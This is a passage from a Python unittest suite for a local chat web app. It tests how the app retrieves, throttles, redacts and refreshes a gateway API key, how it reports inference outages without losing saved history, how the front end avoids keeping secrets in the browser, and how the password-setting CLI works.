        p = self.provider(("fail", "down"), ("fail", "down"), ("ok", "KEY-abcdefgh-0003"))
        self.assertFalse(p.ensure())
        self.assertEqual(len(self.runner.calls), 1)
        self.clock.t += 10
        self.assertFalse(p.ensure())
        self.assertEqual(len(self.runner.calls), 1)                  # throttled: status polling cannot spawn ssh repeatedly
        self.clock.t += 21
        self.assertFalse(p.ensure())
        self.assertEqual(len(self.runner.calls), 2)
        self.clock.t += 31
        self.assertTrue(p.ensure())
        self.assertEqual(len(self.runner.calls), 3)
        self.assertTrue(p.ensure())
        self.assertEqual(len(self.runner.calls), 3)

    def test_an_explicit_get_is_not_throttled(self):
        p = self.provider(("fail", "down"), ("ok", "KEY-abcdefgh-0004"))
        self.assertFalse(p.ensure())
        self.assertEqual(p.get(), "KEY-abcdefgh-0004")               # a user's send tries again at once
        self.assertEqual(len(self.runner.calls), 2)

    def test_invalidate_makes_the_next_ensure_fetch_immediately(self):
        p = self.provider(("ok", "KEY-abcdefgh-0005"), ("ok", "KEY-abcdefgh-0006"))
        p.get()
        p.invalidate()
        self.assertFalse(p.state()["available"])
        self.assertTrue(p.ensure())
        self.assertEqual(p.peek(), "KEY-abcdefgh-0006")

    def test_a_failed_refresh_does_not_keep_the_stale_key(self):
        p = self.provider(("ok", "KEY-abcdefgh-0007"), ("fail", "down"))
        p.get()
        with self.assertRaises(upstream.UpstreamError):
            p.get(refresh=True)
        self.assertIsNone(p.peek())
        self.assertFalse(p.state()["available"])

    def test_the_peek_used_for_redaction_never_spawns_ssh(self):
        p = self.provider(("ok", "KEY-abcdefgh-0008"))
        c = upstream.GatewayClient("http://127.0.0.1:1", p)
        self.assertEqual(c._redact("nothing here"), "nothing here")
        self.assertEqual(self.runner.calls, [])
        p.get()
        self.assertEqual(c._redact("the key KEY-abcdefgh-0008 appears"), "the key <redacted> appears")


# ============================================================ a new Kaggle session means a fresh key
class TestFreshKeyPerSession(unittest.TestCase):
    def setUp(self):
        self.td = tempfile.TemporaryDirectory()
        self.note = make_note(self.td.name)
        self.hs = []

    def tearDown(self):
        for h in self.hs:
            h.close()
        self.td.cleanup()

    def harness(self, *results, **kw):
        self.runner = FakeRunner(*results)
        self.provider = upstream.NoteKeyProvider(self.note, runner=self.runner)
        h = Harness(keys=self.provider, **kw)
        self.hs.append(h)
        return h

    def test_a_stale_key_is_replaced_after_a_401_and_the_message_still_completes(self):
        h = self.harness(("ok", "STALE-key-aaaaaaaa"), ("ok", "FRESH-key-bbbbbbbb"))
        h.mock.accept_key = "FRESH-key-bbbbbbbb"                     # the new container's key
        cid = h.new_conv()
        self.assertEqual(h.send(cid, "hello", "req-00000001")[0], 202)
        done = h.wait_done(cid)
        a = [m for m in done["messages"] if m["role"] == "assistant"][0]
        self.assertEqual(a["status"], "complete")
        self.assertEqual(len(self.runner.calls), 2)
        self.assertEqual([ok for ok, _ in h.mock.requests], [False, True])

    def test_a_gateway_restart_is_detected_by_its_uptime_going_backwards(self):
        h = self.harness(("ok", "KEY-session-one-aaa"), ("ok", "KEY-session-two-bbb"))
        h.mock.uptime = 1000
        st = h.client.health()
        self.assertTrue(st["inference_available"])
        self.assertEqual(len(self.runner.calls), 1)
        h.mock.uptime = 1030
        h.client.health()
        self.assertEqual(len(self.runner.calls), 1)                  # same session: the key is kept
        h.mock.uptime = 4                                            # a new Kaggle session: the gateway started again
        h.mock.accept_key = "KEY-session-two-bbb"
        st = h.client.health()
        self.assertEqual(len(self.runner.calls), 2)
        self.assertEqual(self.provider.peek(), "KEY-session-two-bbb")
        self.assertTrue(st["inference_available"])

    def test_an_unreachable_gateway_drops_the_key_and_the_next_contact_fetches_a_fresh_one(self):
        h = self.harness(("ok", "KEY-session-one-aaa"), ("ok", "KEY-session-two-bbb"))
        self.assertTrue(h.client.health()["inference_available"])
        h.mock.health_mode = "down"
        st = h.client.health()
        self.assertFalse(st["reachable"])
        self.assertFalse(st["inference_available"])
        self.assertFalse(st["key_available"])
        self.assertIn("saved conversations are still available", st["inference_message"])
        self.assertIsNone(self.provider.peek())
        h.mock.health_mode = "ok"
        self.assertTrue(h.client.health()["inference_available"])
        self.assertEqual(len(self.runner.calls), 2)

    def test_when_retrieval_fails_history_stays_readable_and_inference_is_reported_unavailable(self):
        h = self.harness(("fail", "SECRET-STDERR-text"))
        cid = h.new_conv()                                           # local history works without any key
        h.db.append_message(cid, "user", "an old question")
        h.db.append_message(cid, "assistant", "an old answer")
        st = h.req("GET", "/api/status")[1]["upstream"]
        self.assertTrue(st["reachable"])
        self.assertFalse(st["key_available"])
        self.assertFalse(st["inference_available"])
        self.assertTrue(st["inference_message"].startswith("Inference is unavailable"))
        self.assertNotIn("SECRET-STDERR", json.dumps(st))
        s, j, _, _ = h.req("GET", f"/api/conversations/{cid}/messages")
        self.assertEqual(s, 200)
        self.assertEqual([m["content"] for m in j["messages"]], ["an old question", "an old answer"])
        self.assertEqual(len(h.req("GET", "/api/conversations")[1]["conversations"]), 1)
        # sending still stores the user's message and reports the failure clearly
        self.assertEqual(h.send(cid, "a new question", "req-00000002")[0], 202)
        done = h.wait_done(cid)
        failed = [m for m in done["messages"] if m["status"] == "failed"]
        self.assertEqual(len(failed), 1)
        self.assertIn("Inference is unavailable", done["turns"][failed[0]["turn_id"]]["error"])
        self.assertNotIn("SECRET-STDERR", json.dumps(done))
        self.assertIn("a new question", [m["content"] for m in h.db.get_messages(cid)])
        self.assertEqual(h.mock.requests, [])                        # no inference request was made without a key

    def test_inference_recovers_when_the_key_can_be_retrieved_again(self):
        h = self.harness(("fail", "down"), ("ok", KEY))
        cid = h.new_conv()
        h.send(cid, "first", "req-00000001")
        h.wait_done(cid)                                             # fails: no key
        h.send(cid, "first", "req-00000001")                         # the UI's Retry re-sends the same request id
        done = h.wait_done(cid)
        statuses = [m["status"] for m in done["messages"] if m["role"] == "assistant"]
        self.assertEqual(statuses[-1], "complete")
        self.assertTrue(self.provider.state()["available"])

    def test_describe_inference_lines(self):
        ok = server.describe_inference({"inference_available": True, "model": "m", "tools": ["a", "b"]})
        self.assertIn("AVAILABLE", ok)
        self.assertIn("a, b", ok)
        bad = server.describe_inference({"inference_available": False, "inference_message": "Inference is unavailable: the API key could not be retrieved - x."})
        self.assertIn("unavailable", bad)
        self.assertIn("local history is not affected", bad)
        self.assertIn("unavailable", server.describe_inference({}).lower())


# ============================================================ UI hygiene + CLI
class TestUiHygiene(unittest.TestCase):
    def test_the_ui_keeps_no_secrets_in_browser_storage_and_sends_the_csrf_header(self):
        js = (HERE.parent / "web" / "app.js").read_text(encoding="utf-8")
        for forbidden in ("localStorage", "sessionStorage", "document.cookie", "indexedDB", "innerHTML", "outerHTML", "eval(", "api_key", "apikey"):
            self.assertNotIn(forbidden, js, forbidden)
        self.assertIn("X-CSRF-Token", js)
        self.assertIn("/api/auth/login", js)
        html = (HERE.parent / "web" / "index.html").read_text(encoding="utf-8")
        self.assertIn('type="password"', html)
        self.assertIn('autocomplete="current-password"', html)
        self.assertNotIn("http://", html)
        self.assertNotIn("https://", html)

    def test_logout_clears_the_conversation_content_from_the_page(self):
        js = (HERE.parent / "web" / "app.js").read_text(encoding="utf-8")
        fn = js[js.index("function onLoggedOut"):js.index("function startApp")]
        for needed in ("els.list.textContent", "els.msgs.textContent", "els.results.textContent", "state.csrf = null", "stopPolling()"):
            self.assertIn(needed, fn)


class TestCli(unittest.TestCase):
    def run_cli(self, *args, stdin=subprocess.DEVNULL):
        r = subprocess.run([sys.executable, "-B", "-I", "-X", "utf8", str(APP), *args], capture_output=True, text=True, stdin=stdin, timeout=60)
        return r.returncode, r.stdout, r.stderr

    def test_set_password_refuses_without_a_terminal_and_writes_nothing(self):
        with tempfile.TemporaryDirectory() as td:
            rc, out, err = self.run_cli("--data-dir", td, "set-password")
            self.assertEqual(rc, 1)
            self.assertIn("terminal", err)
            self.assertFalse((Path(td) / authmod.AUTH_FILE).exists())

    def test_set_password_does_not_take_a_password_from_a_pipe(self):
        with tempfile.TemporaryDirectory() as td:
            r = subprocess.run([sys.executable, "-B", "-I", "-X", "utf8", str(APP), "--data-dir", td, "set-password"], input="piped-secret-1234\npiped-secret-1234\n",
                               capture_output=True, text=True, timeout=60)
            self.assertEqual(r.returncode, 1)
            self.assertFalse((Path(td) / authmod.AUTH_FILE).exists())
            self.assertNotIn("piped-secret", r.stdout + r.stderr)

    def test_auth_status_never_shows_secrets(self):
        with tempfile.TemporaryDirectory() as td:
            rc, out, err = self.run_cli("--data-dir", td, "auth-status")
            self.assertEqual(rc, 0)
            self.assertIn("NOT SET", out)
            store_in(td).set_password(TEST_PW)
            d = json.loads((Path(td) / authmod.AUTH_FILE).read_text())
            rc, out, err = self.run_cli("--data-dir", td, "auth-status")
            self.assertIn("set (generation 1", out)
            for secret in (TEST_PW, d["hash"], d["salt"]):
                self.assertNotIn(secret, out + err)

    def test_serve_refuses_without_a_password(self):
        with tempfile.TemporaryDirectory() as td:
            self.assertEqual(self.run_cli("--data-dir", td, "init")[0], 0)
            rc, out, err = self.run_cli("--data-dir", td, "serve", "--port", "0")
            self.assertEqual(rc, 1)
            self.assertIn("set-password", err)
            self.assertNotIn("running at", out)

    def _call_set_password(self, td, answers):
        import app
        args = types.SimpleNamespace(data_dir=td)
        out, err = io.StringIO(), io.StringIO()
        with mock.patch("getpass.getpass", side_effect=list(answers)), mock.patch.object(app, "_interactive_console", lambda: True), \
                contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            rc = app.cmd_set_password(args)
        return rc, out.getvalue(), err.getvalue()

    def test_set_password_interactive_flow(self):
        with tempfile.TemporaryDirectory() as td:
            store = authmod.PasswordStore(Path(td) / authmod.AUTH_FILE)
            rc, out, err = self._call_set_password(td, ["first password 123", "different entry 456"])
            self.assertEqual(rc, 1)
            self.assertFalse(store.is_configured())
            self.assertIn("differ", err)
            with self.assertRaises(authmod.AuthConfigError):
                self._call_set_password(td, ["short", "short"])
            self.assertFalse(store.is_configured())
            rc, out, err = self._call_set_password(td, ["first password 123", "first password 123"])
            self.assertEqual(rc, 0)
            self.assertIn("generation 1", out)
            self.assertTrue(store.verify("first password 123"))
            for text in (out, err):
                self.assertNotIn("first password 123", text)
            with self.assertRaises(authmod.AuthConfigError):                                     # changing needs the current password
                self._call_set_password(td, ["wrong current one", "second password 456", "second password 456"])
            self.assertTrue(store.verify("first password 123"))
            rc, out, err = self._call_set_password(td, ["first password 123", "second password 456", "second password 456"])
            self.assertEqual(rc, 0)
            self.assertIn("generation 2", out)
            self.assertIn("login session", out)
            self.assertTrue(store.verify("second password 456"))


if __name__ == "__main__":
    unittest.main()
